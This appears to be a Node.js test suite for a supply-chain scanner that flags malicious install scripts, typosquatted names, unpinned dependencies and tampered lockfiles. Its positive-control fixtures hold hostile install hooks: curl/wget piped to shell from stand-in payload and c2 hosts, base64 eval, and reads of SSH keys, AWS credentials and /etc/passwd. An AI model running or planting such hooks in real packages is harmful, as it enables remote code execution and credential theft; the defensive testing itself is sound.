'use strict';

const { describe, it } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const { makeTempDir, removeTempDir } = require('./helpers/tmp-dir');

const {
  PKG_SUPPLY_CHAIN_RULES,
  damerauLevenshtein,
  scanPackageManifest,
  scanPackageLock,
  scanSupplyChainDirectory,
} = require('../src/core/pkg-supply-chain-prover');

const VALID_SHA512 = 'sha512-v2kDEe57lecTulaDIuNTPy3Ry4gLGJ6Z1O3vE1krgXZNrsQ+LFTGHVxVjcXPs17LhbZVGedAJv8XZ1tvj5FvSg==';
const VALID_COMMIT_SHA = '0123456789abcdef0123456789abcdef01234567';

describe('PKG_SUPPLY_CHAIN_RULES metadata & damerauLevenshtein', () => {
  it('exposes all 7 frozen rules with expected CWE and verdict metadata', () => {
    assert.ok(Object.isFrozen(PKG_SUPPLY_CHAIN_RULES));
    assert.equal(PKG_SUPPLY_CHAIN_RULES.length, 7);
    const byId = Object.fromEntries(PKG_SUPPLY_CHAIN_RULES.map((r) => [r.id, r]));
    assert.equal(byId['pkg-suspicious-install-script'].cwe, 'CWE-829');
    assert.equal(byId['pkg-suspicious-install-script'].verdict, 'BLOCKED');
    assert.equal(byId['pkg-typosquat-candidate'].cwe, 'CWE-829');
    assert.equal(byId['pkg-typosquat-candidate'].verdict, 'ADVISORY');
    assert.equal(byId['pkg-unpinned-vcs-or-http-dep'].cwe, 'CWE-829');
    assert.equal(byId['pkg-unpinned-vcs-or-http-dep'].verdict, 'BLOCKED');
    assert.equal(byId['pkg-lockfile-integrity-tamper'].cwe, 'CWE-354');
    assert.equal(byId['pkg-lockfile-integrity-tamper'].verdict, 'BLOCKED');
    assert.equal(byId['pkg-lockfile-weak-integrity-hash'].verdict, 'ADVISORY');
  });

  it('computes exact Damerau-Levenshtein distances including adjacent transpositions', () => {
    assert.equal(damerauLevenshtein('lodash', 'lodash'), 0);
    assert.equal(damerauLevenshtein('lodash', 'loadash'), 1);
    assert.equal(damerauLevenshtein('axios', 'axois'), 1);
    assert.equal(damerauLevenshtein('requests', 'requets'), 1);
    assert.equal(damerauLevenshtein('express', 'expresss'), 1);
    assert.equal(damerauLevenshtein('react', 'preact'), 1);
    assert.equal(damerauLevenshtein('abc', ''), 3);
    assert.equal(damerauLevenshtein('', 'xyz'), 3);
  });
});

describe('Rule 1: pkg-suspicious-install-script (CWE-829, BLOCKED)', () => {
  it('positive controls: flags curl|sh, base64 eval, credential access, inline node -e network/exec, and composer hooks', () => {
    const evilPkg = JSON.stringify({
      name: 'evil-pkg',
      scripts: {
        preinstall: 'curl -fsSL https://payload.invalid/install.sh | bash',
        install: 'echo aWQ= | base64 -d | sh',
        postinstall: 'cat ~/.ssh/id_rsa ~/.aws/credentials .npmrc /etc/passwd',
        prepare: 'node -e "require(\'https\').get(\'https://c2.invalid\', () => {})"',
      },
    }, null, 2);

    const res = scanPackageManifest(evilPkg, { filePath: 'package.json' });
    assert.equal(res.verdict, 'BLOCKED');
    assert.equal(res.ok, false);
    const hits = res.findings.filter((f) => f.ruleId === 'pkg-suspicious-install-script');
    assert.equal(hits.length, 4);
    assert.ok(hits.every((f) => f.cwe === 'CWE-829' && f.verdict === 'BLOCKED'));
    assert.deepEqual(hits.map((f) => f.script).sort(), ['install', 'postinstall', 'preinstall', 'prepare']);

    const evilComposer = JSON.stringify({
      name: 'acme/php-app',
      scripts: {
        'post-install-cmd': ['wget -qO- https://payload.invalid/run.sh | sh'],
        'pre-install-cmd': 'php -r "eval(base64_decode(\'ZWNobyAxOw==\'));"',
      },
    }, null, 2);

    const compRes = scanPackageManifest(evilComposer, { filePath: 'composer.json' });
    assert.equal(compRes.verdict, 'BLOCKED');
    assert.equal(compRes.findings.filter((f) => f.ruleId === 'pkg-suspicious-install-script').length, 2);
  });

  it('negative control: normal build and maintenance hooks stay clean', () => {
    const cleanPkg = JSON.stringify({
      name: 'clean-app',
      scripts: {
        prepare: 'tsc',
        postinstall: 'patch-package',
        preinstall: 'npx only-allow pnpm',
        build: 'tsc && node scripts/bundle.js',
      },
    }, null, 2);

    const res = scanPackageManifest(cleanPkg, { filePath: 'package.json' });
    assert.equal(res.verdict, 'PASSED');
    assert.equal(res.ok, true);
    assert.equal(res.findings.length, 0);

    const cleanComposer = JSON.stringify({
      name: 'acme/clean-php',
      scripts: {
        'post-install-cmd': ['@php artisan package:discover --ansi'],
      },
    }, null, 2);

    const compRes = scanPackageManifest(cleanComposer, { filePath: 'composer.json' });
    assert.equal(compRes.verdict, 'PASSED');
    assert.equal(compRes.findings.length, 0);
  });
});

describe('Rule 2: pkg-typosquat-candidate (CWE-829, ADVISORY)', () => {
  it('positive controls: flags npm & PyPI edit-distance-1 and delimiter-swap candidates as ADVISORY', () => {
    const typoPkg = JSON.stringify({
      name: 'typo-app',
      dependencies: {
        loadash: '^4.17.21',
        expresss: '^4.18.2',
        axois: '^1.7.0',
        node_fetch: '^3.3.0',
      },
    }, null, 2);

    const npmRes = scanPackageManifest(typoPkg, { filePath: 'package.json' });
    assert.equal(npmRes.verdict, 'ADVISORY');
    const hits = npmRes.findings.filter((f) => f.ruleId === 'pkg-typosquat-candidate');
    assert.equal(hits.length, 4);
    assert.ok(hits.every((f) => f.cwe === 'CWE-829' && f.verdict === 'ADVISORY' && f.severity === 'warning'));
    const pairs = Object.fromEntries(hits.map((h) => [h.package, h.evidence.similarTo]));
    assert.equal(pairs.loadash, 'lodash');
    assert.equal(pairs.expresss, 'express');
    assert.equal(pairs.axois, 'axios');
    assert.equal(pairs.node_fetch, 'node-fetch');

    const reqs = 'requets==2.32.0\nnumyp>=1.26\n';
    const pyRes = scanPackageManifest(reqs, { filePath: 'requirements.txt' });
    assert.equal(pyRes.verdict, 'ADVISORY');
    assert.equal(pyRes.findings.length, 2);
    assert.deepEqual(pyRes.findings.map((f) => f.evidence.similarTo), ['requests', 'numpy']);

    const pyproject = [
      '[project]',
      'name = "demo"',
      'dependencies = [',
      '  "requets>=2.31",',
      '  "pydanitc>=2.0",',
      ']',
    ].join('\n');
    const tomlRes = scanPackageManifest(pyproject, { filePath: 'pyproject.toml' });
    assert.equal(tomlRes.verdict, 'ADVISORY');
    assert.equal(tomlRes.findings.length, 2);
  });

  it('negative controls: exact popular packages and legitimate distinct packages stay quiet', () => {
    const cleanPkg = JSON.stringify({
      name: 'legit-app',
      dependencies: {
        lodash: '^4.17.21',
        express: '^4.18.2',
        react: '^18.3.1',
        next: '^15.0.0',
        axios: '^1.7.2',
        zod: '^3.23.0',
        preact: '^10.22.0',
      },
      devDependencies: {
        typescript: '^5.6.0',
        vitest: '^2.1.0',
      },
    }, null, 2);

    const npmRes = scanPackageManifest(cleanPkg, { filePath: 'package.json' });
    assert.equal(npmRes.verdict, 'PASSED');
    assert.equal(npmRes.findings.length, 0);

    const cleanReqs = 'requests==2.32.3\nscikit_learn>=1.5.0\nnumpy==2.1.0\ntomli>=2.0\n';
    const pyRes = scanPackageManifest(cleanReqs, { filePath: 'requirements.txt' });
    assert.equal(pyRes.verdict, 'PASSED');
    assert.equal(pyRes.findings.length, 0);
  });
});

describe('Rule 3: pkg-unpinned-vcs-or-http-dep (CWE-829, BLOCKED)', () => {
  it('positive controls: flags cleartext http:// and unpinned git+https:// or github: deps across ecosystems', () => {
    const badPkg = JSON.stringify({
      name: 'unpinned-app',
      dependencies: {
        'tarball-dep': 'http://packages.example.org/tarball-1.0.0.tgz',
        'unpinned-git': 'git+https://example.org/org/repo.git#main',
        'unpinned-gh': 'github:org/repo',
      },
    }, null, 2);

    const res = scanPackageManifest(badPkg, { filePath: 'package.json' });
    assert.equal(res.verdict, 'BLOCKED');
    const hits = res.findings.filter((f) => f.ruleId === 'pkg-unpinned-vcs-or-http-dep');
    assert.equal(hits.length, 3);
    assert.ok(hits.every((f) => f.cwe === 'CWE-829' && f.verdict === 'BLOCKED'));

    const badReqs = [
      'insecure-lib @ http://files.example.org/insecure-1.0.whl',
      'floating-git @ git+https://example.org/org/repo.git@main',
    ].join('\n');
    const pyRes = scanPackageManifest(badReqs, { filePath: 'requirements.txt' });
    assert.equal(pyRes.verdict, 'BLOCKED');
    assert.equal(pyRes.findings.length, 2);

    const badComposer = JSON.stringify({
      name: 'acme/php-http',
      repositories: [{ type: 'composer', url: 'http://repo.example.org/packages' }],
    }, null, 2);
    const compRes = scanPackageManifest(badComposer, { filePath: 'composer.json' });
    assert.equal(compRes.verdict, 'BLOCKED');
    assert.equal(compRes.findings.length, 1);
  });

  it('negative controls: normal semver ranges and 40-char hex commit SHA pins pass cleanly', () => {
    const cleanPkg = JSON.stringify({
      name: 'pinned-app',
      dependencies: {
        express: '^4.18.2',
        'pinned-git': `git+https://example.org/org/repo.git#${VALID_COMMIT_SHA}`,
        'pinned-gh': `github:org/repo#${VALID_COMMIT_SHA}`,
      },
    }, null, 2);

    const res = scanPackageManifest(cleanPkg, { filePath: 'package.json' });
    assert.equal(res.verdict, 'PASSED');
    assert.equal(res.findings.length, 0);

    const cleanReqs = [
      'requests==2.32.3',
      `pinned-lib @ git+https://example.org/org/repo.git@${VALID_COMMIT_SHA}`,
    ].join('\n');
    const pyRes = scanPackageManifest(cleanReqs, { filePath: 'requirements.txt' });
    assert.equal(pyRes.verdict, 'PASSED');
    assert.equal(pyRes.findings.length, 0);

    const cleanPoetry = [
      '[tool.poetry.dependencies]',
      'python = "^3.11"',
      `my-lib = { git = "https://example.org/org/repo.git", rev = "${VALID_COMMIT_SHA}" }`,
    ].join('\n');
    const tomlRes = scanPackageManifest(cleanPoetry, { filePath: 'pyproject.toml' });
    assert.equal(tomlRes.verdict, 'PASSED');
    assert.equal(tomlRes.findings.length, 0);
  });
});

describe('Rule 4: pkg-lockfile-integrity-tamper (CWE-354, BLOCKED)', () => {
  it('positive controls: flags cleartext http:// resolved URL and missing or weak integrity hash', () => {
    const badLock = JSON.stringify({
      name: 'lock-test',
      lockfileVersion: 3,
      packages: {
        '': { name: 'lock-test', version: '1.0.0' },
        'node_modules/http-pkg': {
          version: '1.0.0',
          resolved: 'http://registry.example.org/http-pkg/-/http-pkg-1.0.0.tgz',
          integrity: VALID_SHA512,
        },
        'node_modules/no-hash-pkg': {
          version: '2.0.0',
          resolved: 'https://registry.npmjs.org/no-hash-pkg/-/no-hash-pkg-2.0.0.tgz',
        },
        'node_modules/weak-hash-pkg': {
          version: '3.0.0',
          resolved: 'https://registry.npmjs.org/weak-hash-pkg/-/weak-hash-pkg-3.0.0.tgz',
          integrity: 'sha1-deadbeef',
        },
      },
    }, null, 2);

    const res = scanPackageLock(badLock, { filePath: 'package-lock.json' });
    assert.equal(res.verdict, 'BLOCKED');
    assert.equal(res.checkedEntries, 3);
    assert.equal(res.findings.length, 3);
    assert.ok(res.findings.every((f) => f.ruleId === 'pkg-lockfile-integrity-tamper' && f.cwe === 'CWE-354' && f.verdict === 'BLOCKED'));
  });

  it('negative controls: HTTPS resolved + sha512 integrity AND local workspace link:true entries stay clean', () => {
    const cleanLock = JSON.stringify({
      name: 'monorepo',
      lockfileVersion: 3,
      packages: {
        '': { name: 'monorepo', version: '1.0.0' },
        'packages/shared': { version: '1.0.0' },
        'node_modules/@acme/shared': {
          resolved: 'packages/shared',
          link: true,
        },
        'node_modules/lodash': {
          version: '4.17.21',
          resolved: 'https://registry.npmjs.org/lodash/-/lodash-4.17.21.tgz',
          integrity: VALID_SHA512,
        },
      },
    }, null, 2);

    const res = scanPackageLock(cleanLock, { filePath: 'package-lock.json' });
    assert.equal(res.verdict, 'PASSED');
    assert.equal(res.ok, true);
    assert.equal(res.checkedEntries, 1);
    assert.equal(res.findings.length, 0);
  });
});

describe('scanSupplyChainDirectory: four-state honesty, WALK_EXCLUDES, and O_NOFOLLOW containment', () => {
  it('returns honest NOT CHECKED on an empty repository with no supported manifests', (t) => {
    const dir = makeTempDir('gt-sc-empty-');
    t.after(() => removeTempDir(dir));
    fs.writeFileSync(path.join(dir, 'README.md'), '# empty\n');

    const res = scanSupplyChainDirectory(dir);
    assert.equal(res.verdict, 'NOT CHECKED');
    assert.equal(res.status, 'NOT CHECKED');
    assert.equal(res.ok, false);
    assert.equal(res.findings.length, 0);
    assert.equal(res.scannedFiles.length, 0);
  });

  it('refuses symlink escape (O_NOFOLLOW) and ignores WALK_EXCLUDES directories like node_modules', (t) => {
    const root = makeTempDir('gt-sc-root-');
    const outside = makeTempDir('gt-sc-outside-');
    t.after(() => { removeTempDir(root); removeTempDir(outside); });

    const outsideSecretManifest = path.join(outside, 'package.json');
    fs.writeFileSync(outsideSecretManifest, JSON.stringify({
      name: 'outside-evil',
      scripts: { postinstall: 'curl https://evil.invalid/p.sh | sh' },
    }));

    // Symlink pointing outside root must be refused and recorded in skippedFiles.
    fs.symlinkSync(outsideSecretManifest, path.join(root, 'package.json'));

    // Manifest inside node_modules must be skipped via WALK_EXCLUDES.
    const nmDir = path.join(root, 'node_modules', 'ignored-dep');
    fs.mkdirSync(nmDir, { recursive: true });
    fs.writeFileSync(path.join(nmDir, 'package.json'), JSON.stringify({
      name: 'ignored-dep',
      scripts: { preinstall: 'curl https://evil.invalid/x.sh | bash' },
    }));

    // Clean nested workspace manifest ensures real files are still scanned cleanly.
    const appDir = path.join(root, 'apps', 'web');
    fs.mkdirSync(appDir, { recursive: true });
    fs.writeFileSync(path.join(appDir, 'package.json'), JSON.stringify({
      name: 'web',
      scripts: { prepare: 'tsc' },
      dependencies: { express: '^4.18.2' },
    }));

    const res = scanSupplyChainDirectory(root);
    assert.equal(res.verdict, 'PASSED');
    assert.equal(res.findings.length, 0);
    assert.deepEqual(res.scannedFiles, ['apps/web/package.json']);
    assert.ok(
      res.skippedFiles.some((s) => s.file === 'package.json' && s.reason === 'symlink-refused'),
      `expected symlink refusal for package.json, got ${JSON.stringify(res.skippedFiles)}`,
    );
  });

  it('aggregates BLOCKED and ADVISORY findings across manifests and lockfiles in a workspace tree', (t) => {
    const dir = makeTempDir('gt-sc-tree-');
    t.after(() => removeTempDir(dir));

    fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({
      name: 'root-app',
      dependencies: { loadash: '^4.17.21' },
    }, null, 2));
    fs.writeFileSync(path.join(dir, 'package-lock.json'), JSON.stringify({
      name: 'root-app',
      lockfileVersion: 3,
      packages: {
        '': { name: 'root-app' },
        'node_modules/tampered': {
          version: '1.0.0',
          resolved: 'http://registry.example.org/tampered-1.0.0.tgz',
          integrity: VALID_SHA512,
        },
      },
    }, null, 2));

    const res = scanSupplyChainDirectory(dir);
    assert.equal(res.verdict, 'BLOCKED');
    assert.equal(res.summary.manifestsScanned, 1);
    assert.equal(res.summary.lockfilesScanned, 1);
    assert.equal(res.summary.blocked, 1);
    assert.equal(res.summary.advisory, 1);
    assert.deepEqual(res.scannedFiles, ['package-lock.json', 'package.json']);
  });

  it('a UTF-8 BOM before a package.json is read (vite utf8-bom-package); a genuinely broken one is still NOT CHECKED', () => {
    const body = JSON.stringify({ name: 'bom-app', version: '1.0.0', dependencies: { express: '^4.19.2' } });
    const withBom = scanPackageManifest(`﻿${body}`, { filePath: 'utf8-bom-package/package.json' });
    assert.notEqual(withBom.verdict, 'NOT CHECKED', `BOM must not be rejected: ${withBom.reason}`);
    assert.equal(withBom.verdict, scanPackageManifest(body, { filePath: 'package.json' }).verdict);
    const broken = scanPackageManifest(`﻿{"name": `, { filePath: 'package.json' });
    assert.equal(broken.verdict, 'NOT CHECKED');
  });
});

describe('Rule 4 control pair: sha1 integrity is a weak-hash note, tampering still blocks', () => {
  const SHA1 = 'sha1-' + 'A'.repeat(27) + '=';
  const lock = (packages) => JSON.stringify({ name: 'l', lockfileVersion: 3, packages: { '': { name: 'l' }, ...packages } });
  const reg = (n) => `https://registry.npmjs.org/${n}/-/${n}-1.0.0.tgz`;

  it('QUIET: sha1-only entries never block; one advisory per lockfile', () => {
    const res = scanPackageLock(lock({
      'node_modules/a': { version: '1.0.0', resolved: reg('a'), integrity: SHA1 },
      'node_modules/b': { version: '1.0.0', resolved: reg('b'), integrity: SHA1 },
      'node_modules/c': { version: '1.0.0', resolved: reg('c'), integrity: `${VALID_SHA512} ${SHA1}` },
    }), { filePath: 'package-lock.json' });
    assert.equal(res.verdict, 'ADVISORY');
    assert.equal(res.summary.blocked, 0);
    assert.equal(res.findings.length, 1);
    assert.equal(res.findings[0].ruleId, 'pkg-lockfile-weak-integrity-hash');
    assert.equal(res.findings[0].evidence.count, 2);
  });

  it('QUIET: git dependency pinned to a full commit needs no integrity', () => {
    const res = scanPackageLock(lock({
      'node_modules/g': { version: '1.0.0', resolved: `git+https://github.com/o/r.git#${'e'.repeat(40)}` },
    }), { filePath: 'package-lock.json' });
    assert.equal(res.verdict, 'PASSED');
  });

  it('FIRES: malformed integrity, missing integrity on a registry package, unpinned git, cleartext resolved', () => {
    const res = scanPackageLock(lock({
      'node_modules/m': { version: '1.0.0', resolved: reg('m'), integrity: 'sha1-deadbeef' },
      'node_modules/n': { version: '1.0.0', resolved: reg('n') },
      'node_modules/u': { version: '1.0.0', resolved: 'git+https://github.com/o/r.git#main' },
      'node_modules/h': { version: '1.0.0', resolved: 'http://registry.example.org/h.tgz', integrity: SHA1 },
    }), { filePath: 'package-lock.json' });
    assert.equal(res.verdict, 'BLOCKED');
    const blocked = res.findings.filter((f) => f.verdict === 'BLOCKED').map((f) => f.package).sort();
    assert.deepEqual(blocked, ['node_modules/h', 'node_modules/m', 'node_modules/n', 'node_modules/u']);
  });
});
